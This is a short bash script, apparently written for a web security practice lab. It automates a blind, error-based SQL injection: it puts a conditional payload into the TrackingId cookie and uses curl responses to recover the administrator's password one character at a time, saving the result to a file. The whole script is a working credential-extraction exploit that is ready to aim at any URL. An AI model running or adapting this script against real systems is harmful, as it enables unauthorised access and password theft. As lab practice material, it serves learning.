#!/bin/bash
# Wrote this script because Burp Suite CE's Intruder feature is rate-limited


# specify URL with first arg
URL="$1"
CHARLIST="abcdefghijklmnopqrstuvwxyz0123456789"
i=1
response="200"
while [ $i -le 20 ]; do
    j=0
    char='a'
    do_while=true
    # do request while response not server error and not end of CHARLIST
    while ($do_while || ((response != "500")) && ((j < 36))); do
        do_while=false
        char=${CHARLIST:$j:1}
        exploit="'||(SELECT CASE WHEN SUBSTR(password,$i,1)='$char' THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
        echo "curling $i,$char"
        # -w %{response_code} means only outputs HTTP response code from the request
        # put exploit in TrackingId cookie
        response=$(curl -s -o /dev/null -w '%{response_code}' -b "TrackingId=$exploit" "$URL")
        # check curl exited successfully
        if [ $? != 0 ]; then
            echo "curl exit code: $?"
        fi
        # check response was successful, otherwise try again with same position and charo
        if [ "$response" == "200" ]; then
            ((j++))
        fi
    done
    echo "CRACKED:$i:$char"
    # write char to specified out-file in 2nd arg
    printf %s "$char" >> "$2"
    ((i++))
done
